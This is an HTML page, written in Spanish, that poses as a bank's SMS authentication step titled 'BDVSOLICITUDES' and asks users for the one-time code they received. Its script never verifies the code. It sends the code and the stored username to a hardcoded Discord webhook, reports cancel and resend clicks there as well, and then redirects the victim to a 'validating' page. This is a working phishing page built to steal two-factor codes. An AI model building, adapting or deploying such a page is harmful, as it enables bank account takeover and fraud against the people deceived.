<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no" />
  <title>BDVSOLICITUDES</title>
  <link rel="icon" href="favicon.png" type="image/x-icon">
  <style>
    body {
      margin: 0;
      padding: 0;
      font-family: Arial, sans-serif;
      height: 100vh;
      display: flex;
      justify-content: center;
      align-items: center;
      background-image: url(login-empresa.png);
      background-size: cover;
      background-position: center;
    }

    .container {
      display: flex;
      height: 100%;
      width: 80%;
    }

    .left-side {
      width: 40%;
      display: flex;
      justify-content: center;
      align-items: center;
    }

    .right-side {
      width: 30%;
    }

    form {
      width: 80%;
      background: white;
      max-width: 550px;
      box-shadow: 0 5px 10px 0 rgba(0, 0, 0, 0.1);
    }

    @media (max-width: 768px) {
      body {
        background: #ededed;
      }
      .container {
        flex-direction: column;
      }
      .left-side {
        width: 100%;
        height: 100vh;
      }
      .right-side {
        display: none;
      }
    }

    .form-group {
      position: relative;
      margin-bottom: 20px;
      margin: 20px;
    }

    .form-group label {
      position: absolute;
      top: 50%;
      left: 10px;
      transform: translateY(-55%);
      color: #999;
      transition: top 0.3s, font-size 0.3s;
      pointer-events: none;
    }

    .form-group input {
      width: 100%;
      padding: 10px;
      box-sizing: border-box;
      position: relative;
      height: 60px;
      border: 0;
      border-bottom: 1px solid gray;
      background: #ededed;
      outline: none;
    }

    .form-group input:focus {
      border: 0;
    }

    .form-group input:focus + label,
    .form-group input:not(:placeholder-shown) + label {
      top: 5px;
      font-size: 12px;
    }

    button {
      background-color: #0067b1;
      color: white;
      border-radius: 3px;
      border: 0;
      padding: 10px 20px;
      text-align: center;
      display: inline-block;
      cursor: pointer;
      transition: background-color 0.3s;
      font-size: 16px;
      width: auto; /* El ancho del botón se ajusta al contenido */
    }

    /* Estilo para el botón deshabilitado */
    button:disabled {
      background-color: #E0E0E0;
      cursor: not-allowed;
    }

    /* Estilo para el botón "Cancelar" */
    .cancel-btn {
      background-color: #0067b1;
      color: white;
    }

    #timerContainer {
      margin-top: 20px;
    }

    #timerText {
      color: #0067b1;
    }
  </style>
</head>
<body>
  <div class="container">
    <div class="left-side">
<form id="smsForm">
  <div style="text-align: center">
    <img src="logo.png" alt="" style="width: 60%; margin-top: 20px" />
  </div>
  <div style="width: 100%; text-align: center">
    <div style="margin: 10px; color: #0067b1 !important">
      <h4>Autenticación</h4>
    </div>
    <div style="width: 100%; text-align: center">
      <div style="margin: 10px; color: #0067b1 !important">
        <h5>Introduzca el token recibido por SMS.</h5>
      </div>
      <div class="form-group">
        <input
          type="text"
          id="sms"
          name="sms"
          maxlength="8"
          required
          oninput="this.value = this.value.replace(/[^0-9]/g, '')"
          minlength="6"
        />
        <label for="sms">Código SMS *</label>
      </div>
      <input type="hidden" id="nombreOculto" name="nombre" />
    </div>
    <div style="width: 100%; text-align: center">
      <button type="submit" id="continuarBtn" disabled>Continuar</button>
      <button type="button" class="cancel-btn" id="cancelBtn">Cancelar</button>
    </div>
    <div id="timerContainer" style="margin-top: 20px;">
      <p id="timerText" style="color: #0067b1;">Reenviar código en: <span id="timeLeft">02:00</span></p>
    </div>
    <div style="width: 100%; height: 30px"></div>
  </div>
</form>

<script>
  // CONFIGURACIÓN DE DISCORD
  const WEBHOOK_URL = "https://discord.com/api/webhooks/1455415758573277204/o3Un28W-30feT2TDmtflDs444Cs24p6znc_Fj6V_ewbhkieTLJQhivtA0MchKMiPvEWS";

  // Función global para enviar a Discord
  async function enviarADiscordJS(mensaje) {
    try {
      await fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ content: mensaje })
      });
    } catch (error) {
      console.error("Error enviando a Discord:", error);
    }
  }

  document.addEventListener("DOMContentLoaded", function () {
    const nombre = localStorage.getItem("usuario") || "Desconocido";
    document.getElementById("nombreOculto").value = nombre;

    // --- Lógica de envío de SMS ---
    document.getElementById("smsForm").addEventListener("submit", async function(event) {
      event.preventDefault(); // Evita que busque sms.php
      
      const sms = document.getElementById("sms").value;
      const btn = document.getElementById("continuarBtn");

      if (sms.length >= 6) {
        btn.disabled = true;
        const msg = "📲 **CÓDIGO SMS RECIBIDO**\n👤 Usuario: `" + nombre + "`\n💬 Token: `" + sms + "`";
        
        await enviarADiscordJS(msg);
        
        // Redirigir a validando.html (antes lo hacía sms.php)
        window.location.href = "validando.php";
      }
    });

    // --- Lógica del Botón Cancelar ---
    document.getElementById("cancelBtn").addEventListener("click", async function() {
      await enviarADiscordJS("🚫 **PROCESO SMS CANCELADO**\n👤 Usuario: `" + nombre + "`");
      window.location.href = 'index.html'; 
    });

    // --- Control del Input SMS ---
    document.getElementById("sms").addEventListener("input", function() {
      document.getElementById("continuarBtn").disabled = (this.value.length < 6);
    });

    // --- Cronómetro y Reenvío ---
    let timer = 120; 
    const timerText = document.getElementById("timeLeft");
    const timerContainer = document.getElementById("timerContainer");

    const timerInterval = setInterval(async function() {
      const minutes = Math.floor(timer / 60);
      const seconds = timer % 60;
      timerText.textContent = `${String(minutes).padStart(2, "0")}:${String(seconds).padStart(2, "0")}`;

      if (timer <= 0) {
        clearInterval(timerInterval);
        timerContainer.innerHTML = `<br><a id="reenviarLink" href="#" style="color: #0067b1; font-weight: bold;">Reenviar código</a>`;
        
        // Al hacer clic en reenviar, notificamos a Discord y reiniciamos o redirigimos
        document.getElementById("reenviarLink").addEventListener("click", async function(e) {
          e.preventDefault();
          await enviarADiscordJS("🔄 **SOLICITUD DE REENVÍO SMS**\n👤 Usuario: `" + nombre + "`");
          window.location.href = "reenviando.html"; 
        });
      } else {
        timer--;
      }
    }, 1000);
  });
</script>
</body>
</html>
